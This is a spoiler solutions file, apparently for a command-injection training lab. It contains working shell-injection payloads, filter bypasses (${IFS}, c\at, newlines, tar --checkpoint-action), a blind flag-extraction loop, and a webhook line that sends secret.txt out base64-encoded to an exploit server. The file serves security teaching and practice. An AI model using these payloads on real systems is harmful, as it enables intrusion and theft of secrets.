# Solutions · Command injection (Nightshift)

Spoilers. Flags are random for every new container, so this file shows how each key is read.
`tests/solve.py` does the same over HTTP.

App: `http://127.0.0.1:8240` · Exploit server: `http://localhost:8241`

```bash
B=http://127.0.0.1:8240
run() { curl -s "$B/api/$1" --data-urlencode "$2" ${3:+--data-urlencode} ${3:+"$3"}; echo; }
```

`run TOOL FIELD [FIELD]` fills in a tool's form and prints the answer.

| # | Tool | Where your text lands | What gets the key out |
|---|------|-----------------------|-----------------------|
| 1 | Is it up? | at the end of a `curl` command | `;` and a second command |
| 2 | Search the access log | between double quotes | closing the quote, or `$( )` |
| 3 | Reverse lookup | after a check that looks for an IP address anywhere | a real address first |
| 4 | Does it resolve? | output thrown away, yes or no comes back | the exit status of your command |
| 5 | Weekly report | a background command whose output goes to a served file | reading the report |
| 6 | Test a webhook | a background `curl`, nothing kept | `$( )` inside the address |
| 7 | Word count | no spaces, no `cat`, no `secret` | `${IFS}`, `c\at`, `s?cret.txt` |
| 8 | Disk usage | no `; \| & $ ( ) < >` or backticks | a newline |
| 9 | Back up folders | arguments of `tar`, no shell | `--checkpoint-action=exec=` |
| 10 | Restart a service | a second field the form no longer sends | `tag`, with `${IFS}` for spaces |
| 11 | Label printer | quoted, filtered, 32 characters, blind | `$(cat<secret.txt>shared/a)` |

---

## 1 · Is it up?

```bash
run check 'url=x; cat secret.txt'
```

The command is `curl ... $url`. The shell runs curl on `x`, which fails, and then your command.

## 2 · Search the access log

```bash
run quoted 'term=x"; cat secret.txt; echo "'
```

The command is `grep -c -i "TERM" access.log`, built as text with your term between the
quotes. `x; id` only searches for that string. A double quote ends the quoting; the `echo "` at
the end takes the quote that was left over. Without closing anything, `$( )` also runs inside
double quotes, and the error stream shows what it prints:

```bash
run quoted 'term=$(cat secret.txt >&2)'
```

## 3 · Reverse lookup

```bash
run validated 'address=127.0.0.1; cat secret.txt'
```

The check is `preg_match('/\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}/', $address)`: it finds an address
somewhere in the text and is satisfied. Anchoring it (`^...$` with the `D` flag) would have been
enough.

## 4 · Does it resolve?

With `sleep 3` the answer comes three seconds later, so the command runs. `true` answers Yes and
`false` answers No:

```bash
run blind 'name=localhost; sleep 3'
run blind 'name=localhost; true'
run blind 'name=localhost; false'
```

The answer is the exit status of the whole line, which is the status of the last command:
yours. `grep -q` exits 0 when it finds something, so each request is a yes-or-no question:

```bash
k='FLAG{cmdi_'
while [ "${k%\}}" = "$k" ]; do
  for c in 0 1 2 3 4 5 6 7 8 9 a b c d e f '}'; do
    curl -s "$B/api/blind" --data-urlencode "name=localhost; grep -q '^$k$c' secret.txt" | grep -q Yes && { k="$k$c"; break; }
  done
done; echo "$k"
```

Time works as well (`grep -q ... && sleep 2`) and is slower.

## 5 · Weekly report

```bash
R=$(run report 'title=x; cat secret.txt' | grep -o '/reports/[0-9a-f]*\.txt')
sleep 1
curl -s "$B$R"
```

The tool answers with the address the report will have, `/reports/<id>.txt`.

The report is written by `(echo Weekly report: TITLE; date -u; ...) > reports/<id>.txt 2>&1 &`,
with the title pasted in as text. Everything your command prints goes into the file, and the
website serves the folder.

## 6 · Test a webhook

```bash
run webhook 'url=http://localhost:8241/hook?d=$(base64 -w0 secret.txt)'
```

The request arrives in the exploit server's log as `/hook?d=RkxBR3t...`:

```bash
curl -s http://localhost:8241/_/state.json | grep -o 'hook?d=[A-Za-z0-9+/=]*' | head -1 | cut -d= -f2- | base64 --decode
```

Nothing is printed, nothing is written and the command is in the background, so there is no
delay either. The request the tool was always going to make is the only way out, and the shell
expands `$( )` before curl sees the address. base64 keeps the braces of the key out of the URL.

## 7 · Word count

```bash
run words 'page=oncall.md;c\at${IFS}s?cret.txt'
```

Refused: spaces and tabs, and the words cat, more, less, head, tail, secret, key. Not refused:
`;`, `${IFS}` (the shell's own word separator), a backslash inside a word (`c\at` is `cat`),
and `?`, which stands for any one character of a file name. Another way that names nothing on the list: `oncall.md;tac${IFS}s*t.txt`.

## 8 · Disk usage

```bash
curl -s $B/api/chars --data 'folder=exports%0acat secret.txt'
```

`; | & $ ( ) < >` and backticks are refused. A new line separates commands like a semicolon
does, and it is not on the list. The command is `du -sh data/FOLDER`.

## 9 · Back up folders

```bash
run backup 'folders=notes,--checkpoint=1,--checkpoint-action=exec=cat /srv/nightshift/backup/secret.txt'
```

There is no shell: PHP starts `tar` with a list of arguments, one per folder. `notes; id` is a
folder that does not exist. But tar reads every argument that starts with a dash as an option,
and `--checkpoint-action=exec=` runs a program at every checkpoint. `--` before the folder
names would have stopped it. The path is absolute because tar runs after a `-C data`.

## 10 · Restart a service

The page source has a field that was commented out:

```html
<!-- <label for="tag">Tag for the changelog</label> <input id="tag" name="tag">  hidden until the changelog page is finished -->
```

The server still reads it and puts it at the end of `echo restarted web at $(date -u +%H:%M) TAG`,
with its spaces removed:

```bash
run hidden 'service=web' 'tag=;cat${IFS}secret.txt'
```

## 11 · Label printer

```bash
run label 'text=$(cat<secret.txt>shared/a)'
curl -s $B/labels/a
```

The text goes into `echo "TEXT" >> printed.log`, built as a string: double quotes around it, no
quote character allowed, 32 characters at most, and the answer is always "Printed.". `$( )`
runs inside double quotes. `cat<secret.txt` reads without a space, `>shared/a` writes without
a space, and `shared/` is the one folder of this tool the website serves (the print log is not
in it). Proof that it runs, before anything else: `$(sleep${IFS}3)` takes three seconds.
